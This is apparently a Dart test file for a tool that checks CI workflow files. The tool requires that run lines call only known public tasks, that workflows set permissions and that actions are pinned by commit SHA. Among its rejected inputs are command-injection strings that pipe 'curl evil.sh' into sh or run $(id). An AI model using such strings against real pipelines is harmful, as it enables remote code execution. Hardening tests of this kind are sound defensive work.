import 'dart:io';

import 'package:test/test.dart';

import '../tool/src/workflow_rules.dart';

const kTaskfile = '''
version: '3'
tasks:
  analysis:
    cmds: [dart analyze]
  test:
    cmds: [dart test]
  test:each:
    internal: true
    cmds: [dart test]
''';

String workflow(String run) =>
    '''
permissions:
  contents: read
jobs:
  analyze:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0
      - run: $run
''';

void main() {
  final tasks = publicTasks(kTaskfile);

  test('publicTasks leaves out an internal task', () {
    expect(tasks, {'analysis', 'test'});
  });

  test('a run line that calls task with its options and tasks that exist passes', () {
    const run = "task --concurrency 1 --output group --output-group-begin '::group::{{.TASK}}' analysis test";
    expect(checkWorkflow('checks.yaml', workflow(run), tasks), isEmpty);
  });

  test('an inline command, a local task, a task that does not exist, an internal task, or no task fails', () {
    final problems = [
      for (final run in [
        'dart test',
        'task lint',
        'task clones',
        'task test:each',
        'task --concurrency 1',
      ])
        ...checkWorkflow('checks.yaml', workflow(run), tasks),
    ];
    expect(problems, [
      contains('must only call task'),
      contains('the task lint runs only on a local machine'),
      contains('the task clones runs only on a local machine'),
      contains('no task test:each'),
      contains('calls no task'),
    ]);
  });

  test('a shell character, a variable or an option that is not known fails', () {
    final problems = [
      for (final run in [
        'task --taskfile=other.yml test',
        r'task test X=1;curl${IFS}evil.sh|sh',
        r'task test --dir=$(curl${IFS}evil.sh|sh)',
        'task -d other test',
        'task test X=1',
        'task "test\$(id)"',
      ])
        ...checkWorkflow('checks.yaml', workflow(run), tasks),
    ];
    expect(problems, [
      contains('the option --taskfile'),
      contains('the shell character `;`'),
      contains(r'the shell character `$`'),
      contains('the option -d'),
      contains('sets the variable X'),
      contains(r'the shell character `$`'),
    ]);
    expect(checkWorkflow('checks.yaml', workflow('task --output=group --parallel test'), tasks), isEmpty);
  });

  test('a run block of more than one line fails', () {
    const yaml = '''
permissions: {}
jobs:
  test:
    steps:
      - run: |
          task pub-get
          task test
''';
    expect(checkWorkflow('checks.yaml', yaml, tasks), [contains('more than one line')]);
  });

  test('a workflow with no permissions, or an action pinned by a tag, fails', () {
    const yaml = '''
jobs:
  analyze:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: ./local-action
      - run: task analysis
''';
    expect(checkWorkflow('ci.yaml', yaml, tasks), [
      'ci.yaml: the workflow has no top-level permissions. Add "permissions: contents: read".',
      'ci.yaml: the step 1 of the job analyze: the action actions/checkout@v4 is not pinned by a full commit SHA.',
    ]);
  });

  test('the workflows of the repository only call task', () {
    expect(checkWorkflows(Directory('.')), isEmpty);
  });
}
